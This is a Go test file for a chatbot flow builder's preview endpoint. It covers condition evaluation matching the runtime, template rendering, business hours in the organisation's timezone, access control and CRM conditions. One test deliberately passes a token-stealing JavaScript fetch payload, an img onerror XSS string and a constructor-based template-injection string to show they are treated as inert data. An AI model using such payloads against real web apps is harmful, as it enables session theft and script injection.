package handlers

import (
	"encoding/json"
	"testing"
	"time"

	"github.com/google/uuid"
	"github.com/shridarpatil/whatomate/internal/crmcontext"
	"github.com/shridarpatil/whatomate/internal/models"
	"github.com/shridarpatil/whatomate/internal/templating"
	"github.com/shridarpatil/whatomate/test/testutil"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
	"github.com/valyala/fasthttp"
)

// previewUser creates a user in org with the given permission keys.
func previewUser(t *testing.T, app *App, orgID uuid.UUID, keys ...string) *models.User {
	t.Helper()
	role := testutil.CreateTestRoleWithKeys(t, app.DB, orgID, "flow-preview-"+uuid.NewString()[:8], keys)
	return testutil.CreateTestUser(t, app.DB, orgID, testutil.WithRoleID(&role.ID))
}

// callPreview posts body to PreviewFlowEvaluate as user and returns the
// status and decoded response.
func callPreview(t *testing.T, app *App, orgID, userID uuid.UUID, body FlowPreviewRequest) (int, FlowPreviewResponse) {
	t.Helper()
	req := testutil.NewJSONRequest(t, body)
	testutil.SetAuthContext(req, orgID, userID)
	require.NoError(t, app.PreviewFlowEvaluate(req))

	var envelope struct {
		Data FlowPreviewResponse `json:"data"`
	}
	status := req.RequestCtx.Response.StatusCode()
	if status == fasthttp.StatusOK {
		require.NoError(t, json.Unmarshal(req.RequestCtx.Response.Body(), &envelope))
	}
	return status, envelope.Data
}

// runtimeConditionOutcome runs a real condition node through runChatGraph and
// reports the edge it took, observed as the message the bot sent.
func runtimeConditionOutcome(t *testing.T, app *App, account *models.WhatsAppAccount,
	contact *models.Contact, session *models.ChatbotSession, expression string) string {
	t.Helper()
	flow := crmNodeFlow(session.OrganizationID, account.Name, ChatNodeCondition,
		map[string]any{"expression": expression},
		[]any{
			map[string]any{"from": "n1", "to": "yes", "condition": "true"},
			map[string]any{"from": "n1", "to": "no", "condition": "false"},
		})
	require.NoError(t, app.DB.Create(flow).Error)
	require.NoError(t, app.runChatGraph(account, contact, session, flow, "start", "", nil))
	switch lastOutgoing(t, app, contact.ID) {
	case "YES":
		return "true"
	case "NO":
		return "false"
	}
	t.Fatalf("runtime sent neither branch's message for %q", expression)
	return ""
}

// The preview endpoint must answer every condition exactly as the live bot
// does (review SEC-21 / DUP-15): the browser used to get contains, in,
// matches, ?? and unknown identifiers wrong, and had no contact namespace.
func TestPreviewFlowEvaluate_ConditionsMatchRuntime(t *testing.T) {
	variables := map[string]any{
		"name":  "Alice",
		"tier":  "gold",
		"email": "alice@example.com",
	}

	cases := []struct {
		name       string
		expression string
		want       string
	}{
		{"contains", `name contains "lic"`, "true"},
		{"contains miss", `name contains "Bob"`, "false"},
		{"in", `tier in ["gold", "vip"]`, "true"},
		{"matches", `email matches "^a.*@example\\.com$"`, "true"},
		{"nil coalescing", `(nickname ?? "none") == "none"`, "true"},
		{"unknown identifier", `status != "active"`, "true"},
		{"contact namespace", `contact.name == "Preview Contact"`, "true"},
		{"contact tags", `"VIP" in contact.tags`, "true"},
		{"session cannot shadow contact", `contact == "spoofed"`, "false"},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			app, org, account, contact, session := newGraphTestFixtures(t)
			require.NoError(t, app.DB.Model(&models.Contact{}).Where("id = ?", contact.ID).
				Updates(map[string]any{"profile_name": "Preview Contact", "tags": models.JSONBArray{"VIP"}}).Error)
			require.NoError(t, app.DB.Where("id = ?", contact.ID).First(contact).Error)

			vars := map[string]any{"contact": "spoofed"}
			for k, v := range variables {
				vars[k] = v
				session.SessionData[k] = v
			}
			session.SessionData["contact"] = "spoofed"

			runtime := runtimeConditionOutcome(t, app, account, contact, session, tc.expression)

			user := previewUser(t, app, org.ID, "flows.chatbot:write", "contacts:read")
			status, resp := callPreview(t, app, org.ID, user.ID, FlowPreviewRequest{
				Variables: vars,
				ContactID: contact.ID.String(),
				Items:     []FlowPreviewItem{{ID: "c", Kind: "condition", Expression: tc.expression}},
			})
			require.Equal(t, fasthttp.StatusOK, status)
			require.Len(t, resp.Results, 1)

			assert.Equal(t, tc.want, runtime, "runtime outcome")
			assert.Equal(t, runtime, resp.Results[0].Outcome, "preview must agree with the runtime")
			assert.Equal(t, "c", resp.Results[0].ID)
		})
	}
}

// Author text is data. An expression written as a JavaScript payload is
// compiled and run by expr-lang against the flow's variables, exactly as the
// live bot runs it, and never handed to a JavaScript engine. There is no fetch
// or localStorage in that environment, so the only thing the payload can do is
// produce the same outcome the runtime produces. Templates come back as text.
func TestPreviewFlowEvaluate_InjectedPayloadIsData(t *testing.T) {
	app, org, account, contact, session := newGraphTestFixtures(t)
	payload := `fetch('//x?'+localStorage.getItem('token'))||true`
	broken := `fetch('//x?'+localStorage.getItem('token'))`

	runtime := runtimeConditionOutcome(t, app, account, contact, session, payload)

	user := previewUser(t, app, org.ID, "flows.chatbot:write")
	status, resp := callPreview(t, app, org.ID, user.ID, FlowPreviewRequest{
		Variables: map[string]any{"x": "<img src=x onerror=alert(1)>"},
		Items: []FlowPreviewItem{
			{ID: "cond", Kind: "condition", Expression: payload},
			{ID: "tmpl", Kind: "template", Template: "Hi {{x}} {{constructor.constructor('alert(1)')()}}"},
		},
	})
	require.Equal(t, fasthttp.StatusOK, status)
	require.Len(t, resp.Results, 2)

	assert.Equal(t, runtime, resp.Results[0].Outcome, "preview takes the runtime's edge")

	// Without the trailing "|| true" the payload is a call on nil, which
	// expr-lang refuses; the preview reports that, and the edge is the
	// runtime's fallback, false.
	_, failed := callPreview(t, app, org.ID, user.ID, FlowPreviewRequest{
		Items: []FlowPreviewItem{{ID: "b", Kind: "condition", Expression: broken}},
	})
	_, err := evaluateConditionExpression(broken, map[string]any{})
	require.Error(t, err, "the runtime cannot evaluate it either")
	require.Len(t, failed.Results, 1)
	assert.False(t, failed.Results[0].OK)
	assert.NotEmpty(t, failed.Results[0].Error)
	assert.Equal(t, "false", failed.Results[0].Outcome)

	tmpl := resp.Results[1]
	assert.True(t, tmpl.OK)
	assert.Equal(t, templating.Process("Hi {{x}} {{constructor.constructor('alert(1)')()}}",
		map[string]any{"x": "<img src=x onerror=alert(1)>"}), tmpl.Text)
	assert.Contains(t, tmpl.Text, "<img src=x onerror=alert(1)>", "the value is returned verbatim, as text")
}

// Over-long expressions are refused before compiling.
func TestEvaluateConditionExpression_CapsLength(t *testing.T) {
	long := `a == "` + string(make([]byte, maxConditionExpressionLen)) + `"`
	_, err := evaluateConditionExpression(long, nil)
	require.Error(t, err)
}

// Templates render through the runtime's engine, so loops and conditionals
// work in the preview the way the bot sends them (review DUP-20).
func TestPreviewFlowEvaluate_TemplatesUseRuntimeEngine(t *testing.T) {
	app, org, _, contact, _ := newGraphTestFixtures(t)
	require.NoError(t, app.DB.Model(&models.Contact{}).Where("id = ?", contact.ID).
		Update("profile_name", "Dana").Error)

	user := previewUser(t, app, org.ID, "flows.chatbot:write", "contacts:read")
	tmpl := "{{if vip == true}}VIP {{endif}}{{contact.name}}:{{for item in items}} {{item}}{{endfor}}"
	vars := map[string]any{"vip": true, "items": []any{"a", "b"}}

	status, resp := callPreview(t, app, org.ID, user.ID, FlowPreviewRequest{
		Variables: vars,
		ContactID: contact.ID.String(),
		Items:     []FlowPreviewItem{{ID: "t", Kind: "template", Template: tmpl}},
	})
	require.Equal(t, fasthttp.StatusOK, status)
	require.Len(t, resp.Results, 1)

	crm, err := app.flowCRMNamespace(org.ID, crmOpts(contact.ID))
	require.NoError(t, err)
	assert.Equal(t, templating.Process(tmpl, flowVars(crm, vars)), resp.Results[0].Text)
	assert.Equal(t, "VIP Dana: a b", resp.Results[0].Text)
}

// Business hours are decided by schedule.IsOpen in the organization's
// timezone, not the author's browser (review DUP-16).
func TestPreviewFlowEvaluate_BusinessHoursUseOrgTimezone(t *testing.T) {
	app, org, _, _, _ := newGraphTestFixtures(t)
	require.NoError(t, app.DB.Model(&models.Organization{}).Where("id = ?", org.ID).
		Update("settings", models.JSONB{"timezone": "Pacific/Kiritimati"}).Error) // UTC+14
	app.InvalidateOrgSettingsCache(org.ID)

	sched := []any{
		map[string]any{"day": "monday", "enabled": true, "start_time": "09:00", "end_time": "17:00"},
	}
	user := previewUser(t, app, org.ID, "flows.chatbot:write")

	// Sunday 20:00 UTC is Monday 10:00 in Kiritimati: open there, closed in UTC.
	status, resp := callPreview(t, app, org.ID, user.ID, FlowPreviewRequest{
		At:    "2026-11-29T20:00:00Z",
		Items: []FlowPreviewItem{{ID: "h", Kind: "timing", Schedule: sched}},
	})
	require.Equal(t, fasthttp.StatusOK, status)
	assert.Equal(t, "Pacific/Kiritimati", resp.Timezone)
	assert.Equal(t, "in_hours", resp.Results[0].Outcome)

	// Monday 10:00 UTC is Tuesday 00:00 in Kiritimati: closed there.
	_, resp = callPreview(t, app, org.ID, user.ID, FlowPreviewRequest{
		At:    "2026-11-30T10:00:00Z",
		Items: []FlowPreviewItem{{ID: "h", Kind: "timing", Schedule: sched}},
	})
	assert.Equal(t, "out_of_hours", resp.Results[0].Outcome)

	// And the runtime's decision function says the same.
	at, _ := time.Parse(time.RFC3339, "2026-11-29T20:00:00Z")
	assert.Equal(t, "in_hours", evaluateTimingSchedule(at, sched, app.OrgLocation(org.ID), nil))
}

// A contact the caller cannot open is not loadable through the preview, and
// the endpoint needs the flow-editing permission.
func TestPreviewFlowEvaluate_Access(t *testing.T) {
	app, org, _, contact, _ := newGraphTestFixtures(t)

	reader := previewUser(t, app, org.ID, "flows.chatbot:read")
	status, _ := callPreview(t, app, org.ID, reader.ID, FlowPreviewRequest{
		Items: []FlowPreviewItem{{ID: "c", Kind: "condition", Expression: "true"}},
	})
	assert.Equal(t, fasthttp.StatusForbidden, status)

	// Can edit flows, but may only see contacts assigned to them.
	editor := previewUser(t, app, org.ID, "flows.chatbot:write")
	status, _ = callPreview(t, app, org.ID, editor.ID, FlowPreviewRequest{
		ContactID: contact.ID.String(),
		Items:     []FlowPreviewItem{{ID: "c", Kind: "condition", Expression: "true"}},
	})
	assert.Equal(t, fasthttp.StatusNotFound, status)

	// A contact in another organization is not found either.
	otherOrg := testutil.CreateTestOrganization(t, app.DB)
	stranger := testutil.CreateTestContact(t, app.DB, otherOrg.ID)
	admin := previewUser(t, app, org.ID, "flows.chatbot:write", "contacts:read")
	status, _ = callPreview(t, app, org.ID, admin.ID, FlowPreviewRequest{
		ContactID: stranger.ID.String(),
		Items:     []FlowPreviewItem{{ID: "c", Kind: "condition", Expression: "true"}},
	})
	assert.Equal(t, fasthttp.StatusNotFound, status)
}

// crm_condition items go through the shared contact matcher.
func TestPreviewFlowEvaluate_CRMCondition(t *testing.T) {
	app, org, _, contact, _ := newGraphTestFixtures(t)
	require.NoError(t, app.DB.Model(&models.Contact{}).Where("id = ?", contact.ID).
		Update("tags", models.JSONBArray{"VIP"}).Error)
	user := previewUser(t, app, org.ID, "flows.chatbot:write", "contacts:read")

	filter := func(tag string) map[string]any {
		return map[string]any{"op": "and", "rules": []any{
			map[string]any{"field": "tags", "operator": "contains_any", "value": []any{tag}},
		}}
	}
	status, resp := callPreview(t, app, org.ID, user.ID, FlowPreviewRequest{
		ContactID: contact.ID.String(),
		Items: []FlowPreviewItem{
			{ID: "yes", Kind: "crm_condition", Filter: filter("VIP")},
			{ID: "no", Kind: "crm_condition", Filter: filter("Nope")},
		},
	})
	require.Equal(t, fasthttp.StatusOK, status)
	assert.Equal(t, "true", resp.Results[0].Outcome)
	assert.Equal(t, "false", resp.Results[1].Outcome)

	// Without a sample contact it says so rather than guessing.
	_, resp = callPreview(t, app, org.ID, user.ID, FlowPreviewRequest{
		Items: []FlowPreviewItem{{ID: "x", Kind: "crm_condition", Filter: filter("VIP")}},
	})
	assert.False(t, resp.Results[0].OK)
	assert.NotEmpty(t, resp.Results[0].Error)
}

func crmOpts(contactID uuid.UUID) crmcontext.Opts {
	return crmcontext.Opts{ContactID: contactID, IncludeFields: true}
}
